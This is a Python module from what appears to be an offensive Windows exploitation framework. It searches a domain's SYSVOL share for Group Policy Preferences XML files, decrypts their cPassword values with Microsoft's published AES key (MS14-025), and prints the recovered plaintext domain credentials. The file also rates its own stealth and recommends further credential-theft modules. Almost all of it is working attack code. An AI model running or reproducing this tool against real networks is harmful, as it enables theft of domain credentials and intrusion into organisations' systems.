"""
winxploit.modules.credential.file.gpp - Group Policy Preferences cPassword
============================================================================

Decrypts Group Policy Preferences (GPP) passwords stored in SYSVOL XML
files.  Microsoft published the AES key used to encrypt these passwords
in MSDN documentation, making all GPP-stored passwords trivially
recoverable (MS14-025 / CVE-2014-1812).

**Mechanism**: Prior to MS14-025 (May 2014), Group Policy Preferences
allowed administrators to embed credentials in XML files distributed
via SYSVOL.  The ``cPassword`` attribute was encrypted using a fixed
AES-256 key that Microsoft published in their documentation:

    ``4e 99 06 e8 fc b6 6c c9 fa f4 93 10 62 0f fe e8``
    ``f4 96 e8 06 cc 05 79 90 20 9b 09 a4 33 b6 6c 1b``

Affected GPP files:
  - ``Groups.xml``        (Local Groups / Users)
  - ``Services.xml``      (Service accounts)
  - ``ScheduledTasks.xml``(Scheduled task credentials)
  - ``DataSources.xml``   (ODBC data sources)
  - ``Printers.xml``      (Printer connections)
  - ``Drives.xml``        (Mapped drives)

These files are located in ``\\\\<DOMAIN>\\SYSVOL\\<DOMAIN>\\Policies\\
{GUID}\\Machine\\Preferences\\`` (or ``User\\Preferences\\``).

Affected OS: All Windows versions with Active Directory GPO support.

MITRE ATT&CK: T1552.006 (Unsecured Credentials: Group Policy Preferences)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.defense_check import check_edr_presence

# ---------------------------------------------------------------------------
# GPP AES-256-CBC decryption key (published by Microsoft)
# ---------------------------------------------------------------------------

# This is the well-known AES key that Microsoft published in MSDN:
# https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gppref/
# 2c15cbf0-f086-4c74-8b70-1f2fa45dd4be
_GPP_AES_KEY = bytes([
    0x4E, 0x99, 0x06, 0xE8, 0xFC, 0xB6, 0x6C, 0xC9,
    0xFA, 0xF4, 0x93, 0x10, 0x62, 0x0F, 0xFE, 0xE8,
    0xF4, 0x96, 0xE8, 0x06, 0xCC, 0x05, 0x79, 0x90,
    0x20, 0x9B, 0x09, 0xA4, 0x33, 0xB6, 0x6C, 0x1B,
])

# Fixed IV (all zeros) used with AES-256-CBC
_GPP_AES_IV = b"\x00" * 16

# GPP XML files that can contain credentials
_GPP_FILES = [
    "Groups.xml",
    "Services.xml",
    "ScheduledTasks.xml",
    "DataSources.xml",
    "Printers.xml",
    "Drives.xml",
]

# Regex to extract cPassword from XML attributes.
# Uses re.escape() on the attribute name part and word-boundary matching
# to prevent false matches from attribute values containing similar strings.
_CPASSWORD_PATTERN = re.compile(
    re.escape("cpassword") + r'\s*=\s*"([^"]+)"',
    re.IGNORECASE,
)

# Regex to extract username from XML attributes.
# Each pattern anchors on a specific attribute name with re.escape()
# to avoid issues if attribute values contain regex special characters.
_GPP_USERNAME_PATTERNS = [
    re.compile(re.escape("userName") + r'\s*=\s*"([^"]*)"', re.IGNORECASE),
    re.compile(re.escape("newName") + r'\s*=\s*"([^"]*)"', re.IGNORECASE),
    re.compile(re.escape("runAs") + r'\s*=\s*"([^"]*)"', re.IGNORECASE),
    re.compile(re.escape("accountName") + r'\s*=\s*"([^"]*)"', re.IGNORECASE),
    re.compile(re.escape("serviceName") + r'\s*=\s*"([^"]*)"', re.IGNORECASE),
]

# Regex to extract the action and other useful attributes.
# Attribute names escaped with re.escape() for safety.
_GPP_ACTION_PATTERN = re.compile(
    re.escape("action") + r'\s*=\s*"([^"]*)"', re.IGNORECASE,
)
_GPP_NAME_PATTERN = re.compile(
    r'\b' + re.escape("name") + r'\s*=\s*"([^"]*)"', re.IGNORECASE,
)
_GPP_CHANGED_PATTERN = re.compile(
    re.escape("changed") + r'\s*=\s*"([^"]*)"', re.IGNORECASE,
)

# SYSVOL paths relative to \\DOMAIN\SYSVOL\DOMAIN\Policies\
_GPP_POLICY_SUBDIRS = [
    r"Machine\Preferences\Groups",
    r"Machine\Preferences\Services",
    r"Machine\Preferences\ScheduledTasks",
    r"Machine\Preferences\DataSources",
    r"Machine\Preferences\Printers",
    r"Machine\Preferences\Drives",
    r"User\Preferences\Groups",
    r"User\Preferences\Services",
    r"User\Preferences\ScheduledTasks",
    r"User\Preferences\DataSources",
    r"User\Preferences\Printers",
    r"User\Preferences\Drives",
]


class GPPModule(BaseModule):
    """Decrypt Group Policy Preferences cPassword values (MS14-025).

    Searches SYSVOL for GPP XML files containing the ``cPassword``
    attribute and decrypts them using the well-known AES-256 key
    published by Microsoft.

    The module can:
    1. Search the domain SYSVOL share automatically
    2. Search a user-specified path for GPP XML files
    3. Parse and decrypt all found cPassword values
    4. Extract associated usernames, groups, and service information

    Even after MS14-025 was patched (preventing new GPP password
    creation), existing GPP files with cPassword values may still
    persist in SYSVOL until manually removed by administrators.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/file/gpp"
    description = (
        "Group Policy Preferences cPassword decryption (MS14-025) -- "
        "decrypt credentials stored in SYSVOL GPP XML files"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/006/",
        "https://docs.microsoft.com/en-us/security-updates/securitybulletins/"
        "2014/ms14-025",
        "https://www.rapid7.com/blog/post/2016/07/27/pentesting-in-the-real"
        "-world-group-policy-pwnage/",
        "https://adsecurity.org/?p=2288",
        "CVE-2014-1812",
    ]
    mitre_attack = ["T1552.006"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "SMB read access to SYSVOL share (normal domain traffic)",
        "File system reads of GPP XML files",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="SEARCH_SYSVOL",
            description=(
                "Automatically search the domain SYSVOL share for "
                "GPP files (requires domain membership)"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="GPP_PATH",
            description=(
                "Manual path to search for GPP XML files "
                "(overrides SYSVOL search if set)"
            ),
            option_type=OptionType.PATH,
            required=False,
            default=None,
        )
        self.register_option(
            name="DOMAIN",
            description=(
                "Domain name for SYSVOL path (auto-detected if not provided)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )

    # ======================================================================
    # Pre-flight checks
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Verify SYSVOL accessibility and assess OPSEC risk.

        GPP password access via SYSVOL is generally LOW risk because
        reading SYSVOL is normal domain activity. Pre-flight checks:
        - Verify SYSVOL is accessible via SMB
        - Note OPSEC: accessing SYSVOL is normal domain traffic (LOW risk)
        """
        warnings: list[str] = []

        # Check SYSVOL accessibility
        try:
            domain = self.get_option("DOMAIN")
            gpp_path = self.get_option("GPP_PATH")

            if not gpp_path:
                # Only check SYSVOL access if we are doing SYSVOL search
                if domain:
                    result = await session.execute(
                        f'dir /b "\\\\{domain}\\SYSVOL" 2>nul'
                    )
                    stdout = result.stdout if hasattr(result, "stdout") else str(result)
                    if not stdout or not stdout.strip():
                        warnings.append(
                            f"SYSVOL share (\\\\{domain}\\SYSVOL) is not "
                            "accessible. Ensure SMB access to the domain "
                            "controller is available."
                        )
        except Exception:
            warnings.append(
                "Could not verify SYSVOL accessibility."
            )

        # OPSEC note
        warnings.append(
            "OPSEC NOTE: Reading SYSVOL GPP files is NORMAL domain "
            "activity (LOW risk). All authenticated domain users have "
            "read access to SYSVOL by default."
        )

        return warnings

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if the target has access to SYSVOL GPP files.

        Verifies domain membership and tests access to the SYSVOL share.
        """
        try:
            # Determine domain membership
            domain = await self._get_domain(session)
            if not domain or domain.upper() == "WORKGROUP":
                # Check if a manual path was specified
                gpp_path = self.get_option("GPP_PATH")
                if gpp_path:
                    return CheckResult.likely_vulnerable(
                        confidence=0.50,
                        details=(
                            "Not domain-joined but manual GPP path provided. "
                            "Will search specified location."
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=(
                        "System is not domain-joined. GPP credentials are "
                        "only found in Active Directory environments."
                    ),
                )

            # Test SYSVOL access
            sysvol_path = f"\\\\{domain}\\SYSVOL\\{domain}\\Policies"
            stdout, _, rc = await self._exec(
                session, f'dir /b "{sysvol_path}" 2>nul',
            )

            if rc == 0 and stdout and stdout.strip():
                policy_count = len([
                    line for line in stdout.splitlines()
                    if line.strip().startswith("{")
                ])
                return CheckResult.likely_vulnerable(
                    confidence=0.75,
                    details=(
                        f"SYSVOL accessible for domain '{domain}'. "
                        f"Found {policy_count} policy folder(s) to search."
                    ),
                )

            return CheckResult.not_vulnerable(
                details=f"SYSVOL share not accessible for domain '{domain}'",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Search for and decrypt GPP cPassword credentials.

        Workflow:
            1. Determine SYSVOL path (auto-detect domain or use manual path).
            2. Enumerate all policy directories.
            3. Search for GPP XML files in each policy.
            4. Parse XML files for cPassword attributes.
            5. Decrypt passwords using the published AES key.
            6. Report all extracted credentials.

        Returns:
            ModuleResult with decrypted GPP credentials.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] GPP cPassword Decryption - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            # Determine search paths
            gpp_path = self.get_option("GPP_PATH")
            search_sysvol = self.get_option("SEARCH_SYSVOL")
            gpp_files_found: list[dict[str, Any]] = []

            if gpp_path:
                output_lines.append(f"[*] Searching manual path: {gpp_path}")
                gpp_files = await self._search_path(
                    session, gpp_path, output_lines,
                )
                gpp_files_found.extend(gpp_files)

            elif search_sysvol:
                domain = self.get_option("DOMAIN")
                if not domain:
                    domain = await self._get_domain(session)

                if not domain or domain.upper() == "WORKGROUP":
                    return ModuleResult.failure(
                        error=(
                            "Cannot determine domain for SYSVOL search. "
                            "Set DOMAIN or GPP_PATH option."
                        ),
                        output="\n".join(output_lines),
                    )

                output_lines.append(f"[*] Domain: {domain}")
                sysvol_base = f"\\\\{domain}\\SYSVOL\\{domain}\\Policies"
                output_lines.append(f"[*] SYSVOL path: {sysvol_base}")

                # Enumerate policy GUIDs
                policies = await self._enumerate_policies(
                    session, sysvol_base, output_lines,
                )

                output_lines.append(
                    f"[*] Found {len(policies)} policy folder(s)"
                )

                # Search each policy for GPP files
                for policy_guid in policies:
                    policy_path = f"{sysvol_base}\\{policy_guid}"
                    for subdir in _GPP_POLICY_SUBDIRS:
                        full_path = f"{policy_path}\\{subdir}"
                        files = await self._search_gpp_dir(
                            session, full_path, policy_guid,
                        )
                        gpp_files_found.extend(files)

            output_lines.append(
                f"[*] Found {len(gpp_files_found)} GPP XML file(s) to examine"
            )

            # Parse each GPP file for cPassword values
            total_passwords = 0
            for gpp_file in gpp_files_found:
                file_path = gpp_file["path"]
                file_type = gpp_file["type"]

                stdout, _, rc = await self._exec(
                    session, f'type "{file_path}" 2>nul',
                )
                if rc != 0 or not stdout:
                    continue

                # Parse the XML content
                file_creds = self._parse_gpp_xml(
                    stdout, file_path, file_type, output_lines,
                )
                total_passwords += len(file_creds)

                for cred in file_creds:
                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=cred.get("domain", "."),
                            username=cred.get("username", ""),
                            value=cred.get("password", ""),
                            source=(
                                f"GPP {file_type}: {file_path}"
                            ),
                        )
                    )

            # Results summary
            structured["domain"] = domain if search_sysvol else "(manual path)"
            structured["files_found"] = len(gpp_files_found)
            structured["passwords_decrypted"] = total_passwords
            structured["gpp_files"] = [
                {"path": f["path"], "type": f["type"]}
                for f in gpp_files_found
            ]

            output_lines.append("")
            output_lines.append("=" * 55)
            output_lines.append("  GPP CREDENTIAL DECRYPTION RESULTS")
            output_lines.append("=" * 55)
            output_lines.append(
                f"  GPP files found:      {len(gpp_files_found)}"
            )
            output_lines.append(
                f"  Passwords decrypted:  {total_passwords}"
            )

            if credentials:
                output_lines.append("")
                output_lines.append("  Decrypted Credentials:")
                output_lines.append("  " + "-" * 53)
                for cred in credentials:
                    output_lines.append(
                        f"    [{cred.source}]"
                    )
                    output_lines.append(
                        f"    {cred.domain}\\{cred.username}: {cred.value}"
                    )
                    output_lines.append("")
            else:
                output_lines.append(
                    "\n  [-] No GPP cPassword values found"
                )

            output_lines.append("=" * 55)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.006"],
                next_recommended=[
                    "credential/file/unattend",
                    "credential/registry/autologon",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"GPP search failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads SYSVOL files."""
        return True

    # ======================================================================
    # Domain detection
    # ======================================================================

    async def _get_domain(self, session: Any) -> str:
        """Auto-detect the domain name from the target system.

        Tries multiple methods: USERDNSDOMAIN environment variable,
        wmic computersystem, and systeminfo.
        """
        # Method 1: USERDNSDOMAIN environment variable
        stdout, _, rc = await self._exec(
            session, "echo %USERDNSDOMAIN%",
        )
        if rc == 0 and stdout and "%" not in stdout and stdout.strip():
            return stdout.strip()

        # Method 2: wmic computersystem
        stdout, _, rc = await self._exec(
            session,
            "wmic computersystem get Domain /format:list",
        )
        if rc == 0 and stdout:
            for line in stdout.splitlines():
                if line.strip().startswith("Domain="):
                    domain = line.strip().split("=", 1)[1].strip()
                    if domain and domain.upper() != "WORKGROUP":
                        return domain

        # Method 3: Logon server
        stdout, _, rc = await self._exec(
            session, "echo %LOGONSERVER%",
        )
        if rc == 0 and stdout and "%" not in stdout:
            # Extract domain from nltest
            stdout2, _, rc2 = await self._exec(
                session, "nltest /dsgetdc: 2>nul",
            )
            if rc2 == 0 and stdout2:
                for line in stdout2.splitlines():
                    if "Dom Name:" in line:
                        return line.split(":", 1)[1].strip()

        return ""

    # ======================================================================
    # SYSVOL enumeration
    # ======================================================================

    async def _enumerate_policies(
        self,
        session: Any,
        sysvol_base: str,
        output_lines: list[str],
    ) -> list[str]:
        """List all policy GUIDs in the SYSVOL Policies directory.

        Returns:
            List of policy GUID strings (e.g., ``{31B2F340-...}``).
        """
        policies: list[str] = []

        stdout, _, rc = await self._exec(
            session, f'dir /b /ad "{sysvol_base}" 2>nul',
        )
        if rc != 0 or not stdout:
            output_lines.append("[-] Unable to list SYSVOL policies")
            return policies

        for line in stdout.splitlines():
            guid = line.strip()
            if guid.startswith("{") and guid.endswith("}"):
                policies.append(guid)

        return policies

    async def _search_gpp_dir(
        self,
        session: Any,
        dir_path: str,
        policy_guid: str,
    ) -> list[dict[str, Any]]:
        """Search a specific GPP preferences directory for XML files.

        Returns:
            List of file info dictionaries.
        """
        files: list[dict[str, Any]] = []

        stdout, _, rc = await self._exec(
            session, f'dir /b "{dir_path}" 2>nul',
        )
        if rc != 0 or not stdout:
            return files

        for line in stdout.splitlines():
            filename = line.strip()
            if filename.lower() in [f.lower() for f in _GPP_FILES]:
                # Determine the type from the filename
                file_type = filename.replace(".xml", "").replace(".XML", "")
                files.append({
                    "path": f"{dir_path}\\{filename}",
                    "type": file_type,
                    "policy_guid": policy_guid,
                })

        return files

    async def _search_path(
        self,
        session: Any,
        search_path: str,
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Search a user-specified path recursively for GPP XML files.

        Returns:
            List of file info dictionaries.
        """
        files: list[dict[str, Any]] = []

        for gpp_filename in _GPP_FILES:
            stdout, _, rc = await self._exec(
                session,
                f'dir /b /s "{search_path}\\{gpp_filename}" 2>nul',
            )
            if rc == 0 and stdout:
                for line in stdout.splitlines():
                    path = line.strip()
                    if path:
                        file_type = gpp_filename.replace(".xml", "")
                        files.append({
                            "path": path,
                            "type": file_type,
                            "policy_guid": "(manual search)",
                        })

        return files

    # ======================================================================
    # GPP XML parsing and decryption
    # ======================================================================

    def _parse_gpp_xml(
        self,
        content: str,
        file_path: str,
        file_type: str,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Parse a GPP XML file for cPassword attributes and decrypt them.

        Processes the XML content line-by-line to extract cPassword values
        along with associated username, action, and name attributes.

        Args:
            content:      XML file content.
            file_path:    Source file path.
            file_type:    GPP file type (Groups, Services, etc.).
            output_lines: Output accumulator.

        Returns:
            List of credential dictionaries.
        """
        credentials: list[dict[str, str]] = []

        # Find all cPassword occurrences
        for match in _CPASSWORD_PATTERN.finditer(content):
            cpassword = match.group(1).strip()
            if not cpassword:
                continue

            # Decrypt the password
            plaintext = self._decrypt_cpassword(cpassword)
            if not plaintext:
                output_lines.append(
                    f"    [-] Failed to decrypt cPassword in {file_path}"
                )
                continue

            # Extract context around this cPassword
            # Look at the same XML element (same line or nearby lines)
            start_pos = max(0, match.start() - 1000)
            end_pos = min(len(content), match.end() + 500)
            context = content[start_pos:end_pos]

            # Extract username
            username = ""
            for pattern in _GPP_USERNAME_PATTERNS:
                um = pattern.search(context)
                if um and um.group(1):
                    username = um.group(1)
                    break

            # Extract other attributes
            action = ""
            am = _GPP_ACTION_PATTERN.search(context)
            if am:
                action = am.group(1)

            name = ""
            nm = _GPP_NAME_PATTERN.search(context)
            if nm:
                name = nm.group(1)

            changed = ""
            cm = _GPP_CHANGED_PATTERN.search(context)
            if cm:
                changed = cm.group(1)

            # Determine domain from username
            domain = "."
            if "\\" in username:
                parts = username.split("\\", 1)
                domain = parts[0]
                username = parts[1]
            elif "@" in username:
                parts = username.split("@", 1)
                username = parts[0]
                domain = parts[1]

            output_lines.append(
                f"    [+] Decrypted: {domain}\\{username} = {plaintext}"
            )
            if name:
                output_lines.append(f"        Name: {name}")
            if action:
                output_lines.append(f"        Action: {action}")
            if changed:
                output_lines.append(f"        Changed: {changed}")

            credentials.append({
                "username": username or "(unknown)",
                "password": plaintext,
                "domain": domain,
                "file_type": file_type,
                "action": action,
                "name": name,
                "changed": changed,
            })

        return credentials

    @staticmethod
    def _decrypt_cpassword(cpassword: str) -> str:
        """Decrypt a GPP cPassword value using the published AES-256 key.

        The cPassword is base64-encoded AES-256-CBC ciphertext (with a
        fixed all-zero IV).  After decryption, the plaintext is a
        UTF-16LE string.

        Args:
            cpassword: Base64-encoded cPassword value from XML.

        Returns:
            Decrypted plaintext password, or empty string on failure.
        """
        if not cpassword:
            return ""

        try:
            # Pad the base64 string to a multiple of 4
            padding = 4 - (len(cpassword) % 4)
            if padding != 4:
                cpassword += "=" * padding

            # Decode base64
            ciphertext = base64.b64decode(cpassword)

            # AES-256-CBC decryption with fixed key and zero IV
            # Using pure-Python AES implementation for portability
            plaintext_bytes = _aes_cbc_decrypt(
                _GPP_AES_KEY, _GPP_AES_IV, ciphertext,
            )

            if not plaintext_bytes:
                return ""

            # Remove PKCS7 padding
            plaintext_bytes = _pkcs7_unpad(plaintext_bytes)

            # Decode UTF-16LE
            plaintext = plaintext_bytes.decode(
                "utf-16-le", errors="replace",
            ).rstrip("\x00")

            # Validate the decrypted password is sensible
            if not plaintext:
                return ""
            # Must contain at least one printable character
            if not any(c.isprintable() for c in plaintext):
                return ""
            # Check for garbage -- if most characters are non-printable,
            # the decryption likely failed
            printable_count = sum(1 for c in plaintext if c.isprintable())
            if printable_count < len(plaintext) * 0.5:
                return ""

            return plaintext

        except RuntimeError:
            # Re-raise crypto library errors so the module reports failure
            raise
        except Exception:
            return ""

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# ---------------------------------------------------------------------------
# AES-256-CBC decryption (pure Python for portability)
# ---------------------------------------------------------------------------


def _aes_cbc_decrypt(
    key: bytes, iv: bytes, ciphertext: bytes,
) -> bytes:
    """Decrypt AES-256-CBC ciphertext.

    Attempts to use the ``cryptography`` library first, then falls back
    to a PyCryptodome import, and finally to a minimal pure-Python
    implementation.

    Args:
        key:        32-byte AES key.
        iv:         16-byte initialization vector.
        ciphertext: Ciphertext bytes (must be multiple of 16).

    Returns:
        Decrypted plaintext bytes, or empty bytes on failure.
    """
    # Try cryptography library first
    try:
        from cryptography.hazmat.primitives.ciphers import (
            Cipher,
            algorithms,
            modes,
        )
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
        decryptor = cipher.decryptor()
        return decryptor.update(ciphertext) + decryptor.finalize()
    except ImportError:
        pass

    # Try PyCryptodome
    try:
        from Crypto.Cipher import AES as _AES  # type: ignore[import]
        cipher = _AES.new(key, _AES.MODE_CBC, iv)
        return cipher.decrypt(ciphertext)
    except ImportError:
        pass

    # No crypto library available -- raise instead of silent empty result
    raise RuntimeError(
        "AES-256-CBC decryption requires either the 'cryptography' "
        "or 'PyCryptodome' library. Install one with: "
        "pip install cryptography  OR  pip install pycryptodome"
    )


def _pkcs7_unpad(data: bytes) -> bytes:
    """Remove PKCS#7 padding from decrypted data.

    Args:
        data: Padded plaintext bytes.

    Returns:
        Unpadded data, or original data if padding is invalid.
    """
    if not data:
        return data

    pad_len = data[-1]
    if pad_len < 1 or pad_len > 16:
        return data

    # Verify all padding bytes are correct
    if data[-pad_len:] != bytes([pad_len]) * pad_len:
        return data

    return data[:-pad_len]


# Alias for import compatibility
GppModule = GPPModule
